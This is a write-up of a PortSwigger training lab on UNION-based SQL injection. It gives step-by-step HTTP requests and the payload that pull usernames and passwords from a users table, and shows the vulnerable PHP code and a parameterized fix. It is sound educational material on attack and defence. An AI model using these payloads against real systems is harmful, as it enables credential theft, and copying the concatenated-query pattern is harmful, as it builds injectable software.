---
title: "PortSwigger: SQL Injection UNION Attack, Retrieving Data from Other Tables"
description: "Finding the column count, confirming string columns and pulling credentials from the users table with a UNION injection."
date: 2026-11-18
categories: [PortSwigger, Web, Whitebox]
tags: [sqli, union, burp-repeater]
severity: High
---

## Overview

| Field | Detail |
| --- | --- |
| Platform | PortSwigger Web Security Academy |
| Lab | SQL injection UNION attack, retrieving data from other tables |
| Level | Practitioner |
| Goal | Retrieve the `administrator` password from the `users` table and log in |
| Vulnerable input | `category` parameter on `/filter` |

## Recon

The shop has a category filter. Clicking *Gifts* produces:

```http
GET /filter?category=Gifts HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<redacted>
```

Adding a single quote to the value returns a server error instead of a normal page. The input is being placed into a SQL string without escaping.

**Hypothesis:** the value lands in a `WHERE category = '...'` clause of a `SELECT`, so a `UNION` can append rows from another table.

## Exploitation

**1. Count the columns.** A `UNION` needs the same number of columns as the original query. `ORDER BY n` errors once `n` is larger than the column count:

```http
GET /filter?category=Gifts'+ORDER+BY+2-- HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

`ORDER BY 2` returns the page. `ORDER BY 3` returns an error, so the query selects **2 columns**.

**2. Find which columns accept text.**

```http
GET /filter?category=Gifts'+UNION+SELECT+'a','b'-- HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

Both `a` and `b` appear in the page, so both columns are strings.

**3. Pull the credentials.**

```http
GET /filter?category=Gifts'+UNION+SELECT+username,+password+FROM+users-- HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

The product list now includes one row per user, with usernames and passwords rendered as if they were product names and descriptions.

**4. Log in** as `administrator` with the recovered password to solve the lab.

Payload used, decoded:

```sql
' UNION SELECT username, password FROM users--
```

## Root Cause (Whitebox View)

The application builds the query by concatenating the request value:

```php
<?php
$category = $_GET['category'];                                   // SOURCE
$sql = "SELECT name, description FROM products "
     . "WHERE category = '$category' AND released = 1";
$result = $pdo->query($sql);                                     // SINK
```

The `'` in the payload closes the string literal, `UNION SELECT` adds the second query, and `--` comments out the rest of the original statement, including `AND released = 1`.

## Remediation

Use a parameterized query so the value is always treated as data:

```php
<?php
$stmt = $pdo->prepare(
    'SELECT name, description FROM products WHERE category = :category AND released = 1'
);
$stmt->execute([':category' => $_GET['category'] ?? '']);
$result = $stmt->fetchAll();
```

Also store passwords as salted hashes (bcrypt or Argon2), so a leaked table is not a list of working credentials, and give the database account used by the web app read access only to the tables it needs.

## Takeaways

- Count columns first, then test types, then extract. Skipping a step makes errors harder to read.
- The same technique works on any injectable `SELECT`; only the comment syntax and string functions change between databases.
- Confirm manually before reaching for SQLmap. The manual request is also what goes into the report.
